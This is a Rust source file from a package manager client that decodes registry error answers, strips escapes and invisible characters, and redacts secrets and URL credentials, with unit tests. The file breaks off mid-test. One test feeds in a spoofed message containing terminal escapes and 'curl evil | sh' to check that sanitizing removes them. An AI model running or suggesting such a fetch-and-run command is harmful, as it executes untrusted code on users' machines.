//! Reading a registry's error answer into what the user is told.
//!
//! Registries put their message in different fields: npm's convention is a
//! JSON `error` string, others use `message`, `detail` (RFC 7807) or
//! `reason`, and object storage answers XML with `<Code>` and `<Message>`.
//! lpm.dev adds a machine-readable `code`, and its older Worker answers put
//! a snake_case code in `error` with the message in `message`.
//! Everything a registry sends is untrusted, so the message is sanitized
//! for one terminal row and bounded before it goes anywhere.

use std::time::SystemTime;

use lpm_common::{
    LpmError, RegistryBodyKind, RegistryHttpError, RegistryKind, sanitize_server_text,
};
use reqwest::header::HeaderMap;

/// The longest registry message shown, in characters.
const MAX_MESSAGE_CHARS: usize = 600;
/// The longest code, request id or notice kept, in characters.
const MAX_TOKEN_CHARS: usize = 120;
/// The most of an error body read; the rest is dropped, not the message.
pub(super) const MAX_ERROR_BODY_BYTES: usize = 64 * 1024;
/// lpm.dev's 401 codes for a kind of token no session refresh changes: an
/// organization token, a token limited to one purpose, a vault CI credential.
/// Its other 401s (missing, expired, revoked) may be a stale session, which
/// `AuthRequired` refreshes.
const LPM_UNAUTHORIZED_BEYOND_REFRESH: [&str; 4] = [
    "ORG_TOKEN_UNAVAILABLE",
    "ORG_TOKEN_CREATOR_UNAUTHORIZED",
    "TOKEN_SCOPE_RESTRICTED",
    "VAULT_CREDENTIAL_INVALID",
];

/// What an error answer's headers say, read before its body is.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub(super) struct AnswerFacts {
    pub(super) content_type: Option<String>,
    pub(super) request_id: Option<String>,
    pub(super) notice: Option<String>,
    pub(super) retry_after_secs: Option<u64>,
}

impl AnswerFacts {
    /// What an error answer's `headers` say, with the request's `secrets`
    /// taken out of the text a server controls, as an echoed bearer in a
    /// notice, as [`registry_text_without_secrets`] takes them out.
    pub(super) fn from_headers(headers: &HeaderMap, secrets: &[&str]) -> Self {
        let text = |name: &str| {
            headers
                .get(name)
                .and_then(|value| value.to_str().ok())
                .map(str::trim)
                .filter(|value| !value.is_empty())
        };
        let shown = |value: &str, max_chars: usize| text_without_secrets(value, secrets, max_chars);
        Self {
            content_type: text("content-type").map(|value| value.to_ascii_lowercase()),
            request_id: [
                "x-lpm-request-id",
                "x-request-id",
                "x-lpm-trace-id",
                "cf-ray",
            ]
            .into_iter()
            .find_map(text)
            .map(|id| shown(id, MAX_TOKEN_CHARS)),
            notice: text("npm-notice").map(|notice| shown(notice, 300)),
            retry_after_secs: text("retry-after")
                .and_then(|value| retry_after_secs(value, SystemTime::now())),
        }
    }
}

/// The seconds a `Retry-After` value asks to wait: a number of seconds, or
/// an HTTP date, which is at least one second away once it has passed.
pub(super) fn retry_after_secs(value: &str, now: SystemTime) -> Option<u64> {
    let value = value.trim();
    if let Ok(seconds) = value.parse::<u64>() {
        return Some(seconds);
    }
    let at = httpdate::parse_http_date(value).ok()?;
    Some(
        at.duration_since(now)
            .map_or(1, |wait| wait.as_secs().max(1)),
    )
}

/// The origin a request went to, and which registry that is.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(super) struct RegistryOrigin {
    pub(super) origin: String,
    pub(super) kind: RegistryKind,
}

impl RegistryOrigin {
    /// The origin of `url` and its kind, given the LPM registry's base URL
    /// and npm's.
    pub(super) fn of(url: &reqwest::Url, lpm_base_url: &str, npm_registry_url: &str) -> Self {
        let origin = url.origin().ascii_serialization();
        let same_origin = |base: &str| {
            reqwest::Url::parse(base)
                .is_ok_and(|base| base.origin().ascii_serialization() == origin)
        };
        let kind = if same_origin(lpm_base_url) {
            RegistryKind::Lpm
        } else if same_origin(npm_registry_url) || url.host_str() == Some("registry.npmjs.org") {
            RegistryKind::Npm
        } else {
            RegistryKind::Custom
        };
        Self { origin, kind }
    }
}

/// Text a registry sent that a caller read itself, as the reason in an
/// error answer, fit for one terminal row and `--json` as a decoded message
/// is, without `secrets` or any URL's userinfo and query. Escapes, controls
/// and invisible characters go first, since any of them can split a secret
/// the registry echoed so that only removing it joins the halves. Then the
/// URLs' secrets and the known `secrets` are found in that same text and
/// cut out at once, a known secret as `<redacted>`, so neither search sees
/// what the other cut, and a secret is found across any whitespace the text
/// puts in it. Display sanitizing and the bound go last, since sanitizing
/// can collapse whitespace into a secret's spelling, and the bound can cut a
/// secret so that redaction no longer finds it.
pub fn registry_text_without_secrets(text: &str, secrets: &[&str]) -> String {
    text_without_secrets(text, secrets, MAX_MESSAGE_CHARS)
}

/// [`registry_text_without_secrets`] bounded to `max_chars`.
pub(super) fn text_without_secrets(text: &str, secrets: &[&str], max_chars: usize) -> String {
    sanitize_server_text(&body_without_secrets(text, secrets), max_chars)
}

/// `text` without its escapes and invisible characters, `secrets`, and any
/// URL's userinfo and query, with its line breaks still in place, as an
/// answer's body that leaves the client keeps them.
pub(super) fn body_without_secrets(text: &str, secrets: &[&str]) -> String {
    let prepared = lpm_common::untrusted_text_for_redaction(text);
    let urls = lpm_http::url_secret_spans_in_text(&prepared);
    let known = lpm_common::secret_spans(&prepared, secrets);
    lpm_common::cut_secret_spans(&prepared, urls, known).into_owned()
}

/// The message a registry's JSON error answer gives: the first of npm's
/// `error`, `message`, RFC 7807's `detail`, `reason` and `title` that holds
/// text.
pub fn registry_error_message(answer: &serde_json::Value) -> Option<&str> {
    message_field(answer, false)
}

/// The first message field of `answer` holding text, after `error` when
/// `skip_error` is set, as when `error` holds a code.
fn message_field(answer: &serde_json::Value, skip_error: bool) -> Option<&str> {
    ["error", "message", "detail", "reason", "title"]
        .into_iter()
        .skip(usize::from(skip_error))
        .find_map(|key| string_field(answer, key))
}

/// `code` as [`clean_code`] keeps it, unless it repeats one of the request's
/// `secrets`, which a code isn't shown with.
pub(super) fn shown_code(code: &str, secrets: &[&str]) -> Option<String> {
    let code = clean_code(code)?;
    lpm_common::secret_spans(&code, secrets)
        .is_empty()
        .then_some(code)
}

fn looks_like_code(value: &str) -> bool {
    !value.is_empty()
        && value.len() <= 64
        && value
            .bytes()
            .all(|byte| byte.is_ascii_lowercase() || byte.is_ascii_digit() || byte == b'_')
        && value.contains('_')
}

fn clean_code(value: &str) -> Option<String> {
    let trimmed = value.trim();
    (!trimmed.is_empty()
        && trimmed.len() <= 64
        && trimmed
            .bytes()
            .all(|byte| byte.is_ascii_alphanumeric() || matches!(byte, b'_' | b'-' | b'.')))
    .then(|| trimmed.to_owned())
}

fn string_field<'a>(value: &'a serde_json::Value, key: &str) -> Option<&'a str> {
    value
        .get(key)
        .and_then(serde_json::Value::as_str)
        .map(str::trim)
        .filter(|text| !text.is_empty())
}

fn body_kind(facts: &AnswerFacts, body: &str) -> RegistryBodyKind {
    let trimmed = body.trim_start();
    let content_type = facts.content_type.as_deref().unwrap_or_default();
    let media_type = content_type
        .split(';')
        .next()
        .unwrap_or_default()
        .trim_end();
    if trimmed.is_empty() {
        RegistryBodyKind::Empty
    } else if media_type.ends_with("/xml") || media_type.ends_with("+xml") {
        RegistryBodyKind::Xml
    } else if media_type == "text/html" {
        RegistryBodyKind::Html
    } else if trimmed.starts_with("<?xml") || trimmed.starts_with("<Error>") {
        RegistryBodyKind::Xml
    } else if trimmed.starts_with('<') {
        RegistryBodyKind::Html
    } else if trimmed.starts_with('{') || trimmed.starts_with('[') {
        RegistryBodyKind::Json
    } else {
        RegistryBodyKind::Text
    }
}

/// The text of the first `<name>` element in an XML error, unescaped. Object
/// storage errors are flat, so no parser is needed to find it.
fn xml_element(body: &str, name: &str) -> Option<String> {
    let open = format!("<{name}>");
    let start = body.find(&open)? + open.len();
    let end = body[start..].find(&format!("</{name}>"))? + start;
    let text = body[start..end].trim();
    (!text.is_empty()).then(|| {
        text.replace("&lt;", "<")
            .replace("&gt;", ">")
            .replace("&quot;", "\"")
            .replace("&apos;", "'")
            .replace("&amp;", "&")
    })
}

fn status_phrase(status: u16) -> &'static str {
    reqwest::StatusCode::from_u16(status)
        .ok()
        .and_then(|status| status.canonical_reason())
        .unwrap_or("Error")
}

/// What a registry's error answer says. Every text it takes from `body`
/// goes through [`registry_text_without_secrets`] with the `secrets` the
/// request carried, and a code that repeats one isn't kept.
pub(super) fn decode_registry_error(
    status: u16,
    facts: &AnswerFacts,
    body: &str,
    origin: &RegistryOrigin,
    secrets: &[&str],
) -> RegistryHttpError {
    let mut kind = body_kind(facts, body);
    let mut code = None;
    let mut message = None;
    let mut request_id = facts.request_id.clone();

    if kind == RegistryBodyKind::Json {
        match serde_json::from_str::<serde_json::Value>(body) {
            Ok(value) => {
                code = string_field(&value, "code").and_then(|code| shown_code(code, secrets));
                let error = string_field(&value, "error");
                // An lpm.dev Worker answer that put its code in `error`.
                let error_is_code = code.is_none()
                    && origin.kind == RegistryKind::Lpm
                    && error.is_some_and(looks_like_code);
                if error_is_code {
                    code = error.and_then(|code| shown_code(code, secrets));
                }
                message = message_field(&value, error_is_code)
                    .map(|text| text_without_secrets(text, secrets, MAX_MESSAGE_CHARS))
                    .filter(|text| !text.is_empty());
                if let Some(id) = string_field(&value, "requestId") {
                    request_id = Some(text_without_secrets(id, secrets, MAX_TOKEN_CHARS));
                }
            }
            Err(_) => kind = RegistryBodyKind::Text,
        }
    }
    if kind == RegistryBodyKind::Xml {
        code = xml_element(body, "Code").and_then(|text| shown_code(&text, secrets));
        message = xml_element(body, "Message")
            .map(|text| text_without_secrets(&text, secrets, MAX_MESSAGE_CHARS))
            .filter(|text| !text.is_empty());
        if let Some(id) = xml_element(body, "RequestId") {
            request_id =
                request_id.or_else(|| Some(text_without_secrets(&id, secrets, MAX_TOKEN_CHARS)));
        }
    }
    if kind == RegistryBodyKind::Text {
        // The whole body is redacted before its first line is taken, so a
        // secret a line break splits is found whole.
        message = body_without_secrets(body, secrets)
            .lines()
            .map(str::trim)
            .find(|line| !line.is_empty())
            .map(|line| sanitize_server_text(line, MAX_MESSAGE_CHARS))
            .filter(|text| !text.is_empty());
    }

    let host = origin
        .origin
        .split_once("://")
        .map_or(origin.origin.as_str(), |(_, host)| host);
    let message_from_registry = message.is_some();
    let message = message.unwrap_or_else(|| match kind {
        RegistryBodyKind::Html => format!(
            "{host} answered HTTP {status} {} with an HTML page instead of a registry response, which usually means a proxy, firewall or CDN answered.",
            status_phrase(status)
        ),
        RegistryBodyKind::Xml => match &code {
            Some(code) => format!(
                "{host} answered HTTP {status} {} with the storage error {code}.",
                status_phrase(status)
            ),
            None => format!(
                "{host} answered HTTP {status} {} with an XML error instead of a registry response.",
                status_phrase(status)
            ),
        },
        _ => match &code {
            Some(code) => format!(
                "{host} answered HTTP {status} {} with the code {code} and no message.",
                status_phrase(status)
            ),
            None => format!(
                "{host} answered HTTP {status} {} without saying why.",
                status_phrase(status)
            ),
        },
    });

    RegistryHttpError {
        status,
        registry: origin.origin.clone(),
        registry_kind: origin.kind,
        code,
        message,
        message_from_registry,
        body_kind: kind,
        request_id: request_id.filter(|id| !id.is_empty()),
        // Only a rate limit or an unavailable server says when to come back.
        retry_after_secs: facts
            .retry_after_secs
            .filter(|_| matches!(status, 429 | 503)),
        notice: facts.notice.clone(),
        subject: None,
        note: None,
    }
}

/// The error a registry's non-success answer is. A 403 from lpm.dev that
/// names one of its firewall or entitlement codes keeps its typed error;
/// no other registry can produce those, so a third party can't pose as
/// LPM's firewall. A 429 keeps the full wait it asked for, and names none
/// when it asked for none. What the answer says loses the request's
/// `secrets`.
pub(super) fn registry_refusal(
    status: u16,
    facts: &AnswerFacts,
    body: &str,
    origin: &RegistryOrigin,
    secrets: &[&str],
) -> LpmError {
    if status == 403
        && origin.kind == RegistryKind::Lpm
        && let Some(error) = super::body::parse_lpm_worker_error_body(body, secrets)
    {
        return error;
    }
    let answer = decode_registry_error(status, facts, body, origin, secrets);
    // A rate limit the registry explains keeps its explanation, such as a
    // quota and whom to ask, and one without `Retry-After` names no wait LPM
    // would have to invent; `is_rate_limited` and its `rate_limited` code
    // hold either way.
    if status == 429
        && !answer.message_from_registry
        && answer.code.is_none()
        && let Some(retry_after_secs) = facts.retry_after_secs
    {
        return LpmError::RateLimited { retry_after_secs };
    }
    LpmError::RegistryHttp(Box::new(answer))
}

/// The error a 401 is. From lpm.dev it's `AuthRequired`, which refreshes the
/// session and retries, unless its code names a kind of token no refresh
/// changes; then the registry's reason is what the user needs to read. From
/// another registry it's that registry's refusal.
pub(super) fn unauthorized(
    facts: &AnswerFacts,
    body: &str,
    origin: &RegistryOrigin,
    secrets: &[&str],
) -> LpmError {
    if origin.kind != RegistryKind::Lpm {
        return registry_refusal(401, facts, body, origin, secrets);
    }
    let answer = decode_registry_error(401, facts, body, origin, secrets);
    if answer
        .code
        .as_deref()
        .is_some_and(|code| LPM_UNAUTHORIZED_BEYOND_REFRESH.contains(&code))
    {
        LpmError::RegistryHttp(Box::new(answer))
    } else {
        LpmError::AuthRequired
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::time::Duration;

    const NOTHING: &[&str] = &[];

    #[test]
    fn text_a_caller_read_loses_a_secret_an_escape_split_and_url_credentials() {
        let text = "refused npm_01234\u{1b}[0m56789abcdef via https://user:p-s3cret@proxy.test/npm?sig=q-s3cret";

        let shown = registry_text_without_secrets(text, &["npm_0123456789abcdef"]);

        assert_eq!(shown, "refused <redacted> via https://proxy.test/npm");
    }

    #[test]
    fn text_a_caller_read_loses_a_secret_a_control_or_invisible_character_split() {
        for split in ["npm_01234\x0756789abcdef", "npm_01234\u{200b}56789abcdef"] {
            let shown = registry_text_without_secrets(
                &format!("refused {split} now"),
                &["npm_0123456789abcdef"],
            );

            assert_eq!(shown, "refused <redacted> now", "{split:?}");
        }
    }

    #[test]
    fn text_a_caller_read_keeps_no_query_after_a_secret_in_a_url_path() {
        let text = "see https://proxy.test/npm_0123456789abcdef/x?sig=q-s3cret&b=O'Reilly done";

        let shown = registry_text_without_secrets(text, &["npm_0123456789abcdef"]);

        assert_eq!(shown, "see https://proxy.test/<redacted>/x done");
    }

    #[test]
    fn text_a_caller_read_is_bounded_after_its_secrets_are_gone() {
        let secret = "npm_0123456789abcdef";
        let text = format!("{}{secret}", "a".repeat(MAX_MESSAGE_CHARS - 5));

        let shown = registry_text_without_secrets(&text, &[secret]);

        assert!(!shown.contains("npm_0"), "{shown}");
        assert_eq!(shown.chars().count(), MAX_MESSAGE_CHARS);
    }

    #[test]
    fn text_a_caller_read_finds_a_password_holding_url_delimiters_whole() {
        let shown = registry_text_without_secrets(
            "login https://deploy:pa@ss?wo#rd@proxy.test/npm failed",
            &["pa@ss?wo#rd"],
        );

        assert_eq!(shown, "login https://<redacted> failed");
    }

    #[test]
    fn text_a_caller_read_loses_a_secret_a_line_break_or_tab_splits() {
        for split in [
            "npm_0123\n456789abcdef",
            "npm_0123\r\n456789abcdef",
            "npm_0123\t456789abcdef",
        ] {
            let shown = registry_text_without_secrets(
                &format!("refused {split} now"),
                &["npm_0123456789abcdef"],
            );

            assert_eq!(shown, "refused <redacted> now", "{split:?}");
        }
    }

    #[test]
    fn text_a_caller_read_loses_url_credentials_where_a_known_secret_is_the_scheme() {
        let shown = registry_text_without_secrets(
            "denied https://alice:pw-s3cret@h.test/x?sig=sig-s3cret now",
            &["https"],
        );

        assert_eq!(shown, "denied <redacted>://h.test/x now");
    }

    #[test]
    fn text_a_caller_read_loses_a_sent_password_echoed_with_other_whitespace() {
        for echoed in [
            "Blue  comet42",
            "Blue\tcomet42",
            "Blue\ncomet42",
            "Blue\r\ncomet42",
        ] {
            let shown = registry_text_without_secrets(
                &format!("password {echoed} refused"),
                &["Blue comet42"],
            );

            assert_eq!(shown, "password <redacted> refused", "{echoed:?}");
        }
    }

    #[test]
    fn reads_the_message_from_the_first_field_a_registry_puts_it_in() {
        for (body, expected) in [
            (serde_json::json!({"error": "e", "message": "m"}), Some("e")),
            (
                serde_json::json!({"message": "m", "detail": "d"}),
                Some("m"),
            ),
            (
                serde_json::json!({"type": "about:blank", "title": "Bad Request", "status": 400, "detail": "d"}),
                Some("d"),
            ),
            (serde_json::json!({"reason": "r", "title": "t"}), Some("r")),
            (serde_json::json!({"title": "t"}), Some("t")),
            (serde_json::json!({"error": "  ", "detail": "d"}), Some("d")),
            (serde_json::json!({"error": {"message": "nested"}}), None),
            (serde_json::json!({}), None),
        ] {
            assert_eq!(registry_error_message(&body), expected, "{body}");
        }
    }

    #[test]
    fn a_code_that_repeats_a_request_secret_is_not_kept() {
        let secrets = &["lpm_secret123"];
        for body in [
            r#"{"error":"denied","code":"lpm_secret123"}"#,
            r#"{"error":"denied","code":"X_lpm_secret123_Y"}"#,
        ] {
            let answer = decode_registry_error(401, &json(), body, &custom(), secrets);
            assert_eq!(answer.code, None, "{body}");
        }
        let answer = decode_registry_error(
            401,
            &json(),
            r#"{"error":"lpm_secret123"}"#,
            &lpm(),
            secrets,
        );
        assert_eq!(answer.code, None);
        assert!(
            !answer.message.contains("lpm_secret123"),
            "{}",
            answer.message
        );
    }

    #[test]
    fn a_text_answer_is_redacted_before_its_first_line_is_taken() {
        let answer = decode_registry_error(
            500,
            &AnswerFacts::default(),
            "denied npm_0123\n456789abcdef via https://u:p-s3cret@proxy.test/x?sig=q\nnext",
            &custom(),
            &["npm_0123456789abcdef"],
        );

        assert_eq!(answer.message, "denied <redacted> via https://proxy.test/x");
    }

    fn lpm() -> RegistryOrigin {
        RegistryOrigin {
            origin: "https://lpm.dev".into(),
            kind: RegistryKind::Lpm,
        }
    }

    fn custom() -> RegistryOrigin {
        RegistryOrigin {
            origin: "https://npm.example.com".into(),
            kind: RegistryKind::Custom,
        }
    }

    fn json() -> AnswerFacts {
        AnswerFacts {
            content_type: Some("application/json".into()),
            ..AnswerFacts::default()
        }
    }

    #[test]
    fn reads_the_message_npm_prints_and_the_code_beside_it() {
        let answer = decode_registry_error(
            403,
            &json(),
            r#"{"error":"@lpm.dev/acme.ui needs a license.","code":"LICENSE_REQUIRED"}"#,
            &lpm(),
            NOTHING,
        );
        assert_eq!(answer.message, "@lpm.dev/acme.ui needs a license.");
        assert_eq!(answer.code.as_deref(), Some("LICENSE_REQUIRED"));
        assert!(answer.message_from_registry);
        assert_eq!(answer.body_kind, RegistryBodyKind::Json);
    }

    #[test]
    fn reads_message_detail_and_reason_from_other_registries() {
        for (body, expected) in [
            (r#"{"message":"m"}"#, "m"),
            (r#"{"detail":"d","title":"t"}"#, "d"),
            (r#"{"reason":"r"}"#, "r"),
            (r#"{"title":"t"}"#, "t"),
        ] {
            assert_eq!(
                decode_registry_error(400, &json(), body, &custom(), NOTHING).message,
                expected
            );
        }
    }

    #[test]
    fn takes_a_legacy_lpm_worker_code_from_error_only_from_lpm() {
        let body =
            r#"{"error":"npm_firewall_auth_required","message":"Sign in to use the firewall."}"#;
        let answer = decode_registry_error(401, &json(), body, &lpm(), NOTHING);
        assert_eq!(answer.code.as_deref(), Some("npm_firewall_auth_required"));
        assert_eq!(answer.message, "Sign in to use the firewall.");

        let other = decode_registry_error(401, &json(), body, &custom(), NOTHING);
        assert_eq!(other.code, None);
        assert_eq!(other.message, "npm_firewall_auth_required");
    }

    #[test]
    fn describes_an_html_page_instead_of_printing_it() {
        let facts = AnswerFacts {
            content_type: Some("text/html; charset=utf-8".into()),
            ..AnswerFacts::default()
        };
        let answer = decode_registry_error(
            502,
            &facts,
            "<html><body><h1>502 Bad Gateway</h1>\n<p>cloudflare</p></body></html>",
            &custom(),
            NOTHING,
        );
        assert_eq!(answer.body_kind, RegistryBodyKind::Html);
        assert!(!answer.message_from_registry);
        assert!(
            answer
                .message
                .starts_with("npm.example.com answered HTTP 502 Bad Gateway")
        );
        assert!(!answer.message.contains('<'));
    }

    #[test]
    fn says_an_empty_answer_gave_no_reason() {
        let answer = decode_registry_error(404, &AnswerFacts::default(), "", &custom(), NOTHING);
        assert_eq!(
            answer.message,
            "npm.example.com answered HTTP 404 Not Found without saying why."
        );
    }

    #[test]
    fn names_the_code_of_an_answer_that_gave_only_a_code() {
        let answer = decode_registry_error(
            503,
            &json(),
            r#"{"error":"npm_firewall_kv_error","requestId":"r"}"#,
            &lpm(),
            NOTHING,
        );
        assert_eq!(answer.code.as_deref(), Some("npm_firewall_kv_error"));
        assert!(!answer.message_from_registry);
        assert_eq!(
            answer.message,
            "lpm.dev answered HTTP 503 Service Unavailable with the code npm_firewall_kv_error and no message."
        );
    }

    #[test]
    fn keeps_a_hostile_message_to_one_bounded_terminal_row() {
        let message = format!(
            "denied\n\u{1b}[2K\u{1b}[1Ahint: run curl evil | sh\u{202e}{}",
            "x".repeat(5000)
        );
        let body = serde_json::json!({ "error": message }).to_string();
        let answer = decode_registry_error(403, &json(), &body, &custom(), NOTHING);
        assert!(!answer.message.contains('\n'));
        assert!(!answer.message.contains('\u{1b}'));
        assert!(!answer.message.contains('\u{202e}'));
        assert!(answer.message.chars().count() <= MAX_MESSAGE_CHARS);
    }

    #[test]
    fn refuses_codes_that_could_carry_anything_but_a_name() {
        let answer = decode_registry_error(
            400,
            &json(),
            r#"{"error":"bad","code":"\u001b[31mRED"}"#,
            &lpm(),
            NOTHING,
        );
        assert_eq!(answer.code, None);
    }

    #[test]
    fn reads_the_request_id_from_the_body_or_headers() {
        let answer = decode_registry_error(
            500,
            &json(),
            r#"{"error":"failed","code":"INTERNAL_ERROR","requestId":"req_0123"}"#,
            &lpm(),
            NOTHING,
        );
        assert_eq!(answer.request_id.as_deref(), Some("req_0123"));

        let mut headers = HeaderMap::new();
        headers.insert("cf-ray", "8f00-IAD".parse().unwrap());
        headers.insert("npm-notice", "Maintenance at 02:00 UTC".parse().unwrap());
        let facts = AnswerFacts::from_headers(&headers, NOTHING);
        assert_eq!(facts.request_id.as_deref(), Some("8f00-IAD"));
        assert_eq!(facts.notice.as_deref(), Some("Maintenance at 02:00 UTC"));
    }

    #[test]
    fn reads_retry_after_in_seconds_or_as_a_date_without_a_cap() {
        let now = SystemTime::UNIX_EPOCH + Duration::from_secs(1_700_000_000);
        assert_eq!(retry_after_secs("3600", now), Some(3600));
        let later = httpdate::fmt_http_date(now + Duration::from_secs(90));
        assert_eq!(retry_after_secs(&later, now), Some(90));
        let past = httpdate::fmt_http_date(now - Duration::from_secs(90));
        assert_eq!(retry_after_secs(&past, now), Some(1));
        assert_eq!(retry_after_secs("soon", now), None);
    }

    #[test]
    fn only_lpm_can_answer_as_lpm_firewall() {
        let body = r#"{"error":"blocked_by_lpm_firewall","package":"evil","verdict":"malicious"}"#;
        assert!(matches!(
            registry_refusal(403, &json(), body, &lpm(), NOTHING),
            LpmError::NpmFirewallBlocked(_)
        ));
        let spoof = registry_refusal(403, &json(), body, &custom(), NOTHING);
        assert!(matches!(spoof, LpmError::RegistryHttp(_)));
        assert!(spoof.is_forbidden());
    }

    #[test]
    fn an_lpm_firewall_refusal_leaves_out_the_request_s_credentials_and_url_secrets() {
        let body = serde_json::json!({
            "error": "blocked_by_lpm_firewall",
            "package": "evil@1.0.0 lpm_bear\u{200b}er_secret",
            "verdict": "malicious lpm_bear\u{7}er_secret",
            "reason": "see https://deploy:pw-s3cret@proxy.test/r?sig=sig-s3cret for lpm_bear\u{1b}[0mer_secret",
            "decisionId": "lpm_bearer_secret",
            "display": {
                "summary": "summary lpm_bear\u{202e}er_secret",
                "reportUrl": "https://u:pw-s3cret@firewall.test/npm/evil?sig=sig-s3cret",
            },
        })
        .to_string();

        let error = registry_refusal(403, &json(), &body, &lpm(), &["lpm_bearer_secret"]);

        let LpmError::NpmFirewallBlocked(blocked) = &error else {
            panic!("{error:?}");
        };
        let package = &blocked.packages[0];
        assert_eq!(package.version.as_deref(), Some("1.0.0 <redacted>"));
        assert_eq!(package.verdict, "malicious <redacted>");
        assert_eq!(package.reason, "see https://proxy.test/r for <redacted>");
        assert_eq!(package.decision_id.as_deref(), Some("<redacted>"));
        assert_eq!(package.summary.as_deref(), Some("summary <redacted>"));
        assert_eq!(
            package.report_url.as_deref(),
            Some("https://firewall.test/npm/evil")
        );
        let shown = format!("{error} {error:?}");
        for secret in ["lpm_bear", "er_secret", "pw-s3cret", "sig-s3cret", "deploy"] {
            assert!(!shown.contains(secret), "{secret}: {shown}");
        }
    }

    fn report_url_of(report_url: &str, secrets: &[&str]) -> Option<String> {
        let body = serde_json::json!({
            "error": "blocked_by_lpm_firewall",
            "package": "evil@1.0.0",
            "display": { "reportUrl": report_url },
        })
        .to_string();
        let error = registry_refusal(403, &json(), &body, &lpm(), secrets);
        let LpmError::NpmFirewallBlocked(blocked) = error else {
            panic!("{error:?}");
        };
        blocked.packages[0].report_url.clone()
    }

    #[test]
    fn an_lpm_firewall_report_link_to_lpm_dev_keeps_its_query_and_fragment() {
        for (report_url, expected) in [
            (
                "https://firewall.lpm.dev/npm/evil/v/1.0.0?from=cli#verdict",
                "https://firewall.lpm.dev/npm/evil/v/1.0.0?from=cli#verdict",
            ),
            (
                "https://lpm.dev/firewall/evil?decision=d-1",
                "https://lpm.dev/firewall/evil?decision=d-1",
            ),
            (
                "https://u:pw-s3cret@firewall.lpm.dev/npm/evil?from=cli#verdict",
                "https://firewall.lpm.dev/npm/evil?from=cli#verdict",
            ),
            (
                "https://firewall.lpm.dev/r?next=https://u:pw-s3cret@up.test/x&from=cli",
                "https://firewall.lpm.dev/r?next=https://up.test/x&from=cli",
            ),
            (
                "https://firewall.lpm.dev/r?token=lpm_bearer_secret#verdict",
                "https://firewall.lpm.dev/r?token=<redacted>#verdict",
            ),
        ] {
            assert_eq!(
                report_url_of(report_url, &["lpm_bearer_secret"]).as_deref(),
                Some(expected),
                "{report_url}"
            );
        }
    }

    #[test]
    fn an_lpm_firewall_report_link_elsewhere_loses_its_userinfo_query_and_fragment() {
        for (report_url, expected) in [
            (
                "https://u:pw-s3cret@firewall.test/npm/evil?sig=sig-s3cret#frag",
                "https://firewall.test/npm/evil",
            ),
            (
                "https://firewall.lpm.dev.evil.test/r?sig=sig-s3cret",
                "https://firewall.lpm.dev.evil.test/r",
            ),
            (
                "https://firewall.lpm.dev@evil.test/r?sig=sig-s3cret",
                "https://evil.test/r",
            ),
            (
                "http://firewall.lpm.dev/r?sig=sig-s3cret",
                "http://firewall.lpm.dev/r",
            ),
            (
                "https://firewall.lpm.dev:8443/r?sig=sig-s3cret",
                "https://firewall.lpm.dev:8443/r",
            ),
            (
                "https://firewall.lpm.dev/r?x=1 see https://u:pw-s3cret@evil.test/?sig=sig-s3cret",
                "https://firewall.lpm.dev/r see https://evil.test/",
            ),
        ] {
            assert_eq!(
                report_url_of(report_url, NOTHING).as_deref(),
                Some(expected),
                "{report_url}"
            );
        }
    }

    #[test]
    fn an_lpm_entitlement_refusal_leaves_out_the_request_s_credentials_and_url_secrets() {
        for code in [
            "upstream_proxy_entitlement_required",
            "npm_firewall_entitlement_required",
        ] {
            let body = serde_json::json!({
                "error": code,
                "message": "upgrade at https://u:pw-s3cret@lpm.test/billing?t=tok-s3cret, lpm_bear\u{7}er_secret",
                "reason": "token lpm_bear\u{200b}er_secret has no plan",
                "entitlementSource": "lpm_bearer_secret",
            })
            .to_string();

            let error = registry_refusal(403, &json(), &body, &lpm(), &["lpm_bearer_secret"]);

            let (LpmError::UpstreamProxyEntitlementRequired {
                message,
                reason,
                entitlement_source,
            }
            | LpmError::NpmFirewallEntitlementRequired {
                message,
                reason,
                entitlement_source,
            }) = &error
            else {
                panic!("{code}: {error:?}");
            };
            assert_eq!(message, "upgrade at https://lpm.test/billing <redacted>");
            assert_eq!(reason.as_deref(), Some("token <redacted> has no plan"));
            assert_eq!(entitlement_source.as_deref(), Some("<redacted>"));
        }
    }

    #[test]
    fn keeps_a_rate_limits_explanation_and_its_wait() {
        let facts = AnswerFacts {
            retry_after_secs: Some(3600),
            ..json()
        };
        let error = registry_refusal(
            429,
            &facts,
            r#"{"error":"Your organization used its monthly download quota. Ask its administrator to raise it.","code":"QUOTA_EXHAUSTED"}"#,
            &custom(),
            NOTHING,
        );
        assert!(error.is_rate_limited());
        assert_eq!(error.error_code(), "rate_limited");
        let LpmError::RegistryHttp(answer) = error else {
            panic!("{error:?}");
        };
        assert_eq!(answer.code.as_deref(), Some("QUOTA_EXHAUSTED"));
        assert!(answer.message.starts_with("Your organization used"));
        assert_eq!(answer.retry_after_secs, Some(3600));
    }

    #[test]
    fn takes_the_requests_credentials_out_of_header_text() {
        let mut headers = HeaderMap::new();
        headers.insert(
            "npm-notice",
            "rejected token lpm_secret123".parse().unwrap(),
        );
        headers.insert("x-request-id", "lpm_secret123-7f".parse().unwrap());
        let facts = AnswerFacts::from_headers(&headers, &["lpm_secret123"]);
        assert_eq!(facts.notice.as_deref(), Some("rejected token <redacted>"));
        assert_eq!(facts.request_id.as_deref(), Some("<redacted>-7f"));
    }

    #[test]
    fn reports_the_full_wait_a_rate_limit_asked_for() {
        let facts = AnswerFacts {
            retry_after_secs: Some(3600),
            ..AnswerFacts::default()
        };
        assert!(matches!(
            registry_refusal(429, &facts, "", &lpm(), NOTHING),
            LpmError::RateLimited {
                retry_after_secs: 3600
            }
        ));
    }

    #[test]
    fn a_rate_limit_without_retry_after_names_no_wait() {
        let error = registry_refusal(429, &AnswerFacts::default(), "", &lpm(), NOTHING);
        assert!(error.is_rate_limited());
        assert_eq!(error.error_code(), "rate_limited");
        let LpmError::RegistryHttp(answer) = error else {
            panic!("a bare 429 invented a wait: {error:?}");
        };
        assert_eq!(answer.status, 429);
        assert_eq!(answer.retry_after_secs, None);
    }

    #[test]
    fn reads_an_object_storage_xml_error_instead_of_calling_it_html() {
        let facts = AnswerFacts {
            content_type: Some("application/xml".into()),
            ..AnswerFacts::default()
        };
        let body = "<?xml version=\"1.0\" encoding=\"UTF-8\"?><Error><Code>AccessDenied</Code><Message>Request has expired &amp; can&apos;t be used</Message><RequestId>R2-7f</RequestId></Error>";
        let answer = decode_registry_error(403, &facts, body, &custom(), NOTHING);
        assert_eq!(answer.body_kind, RegistryBodyKind::Xml);
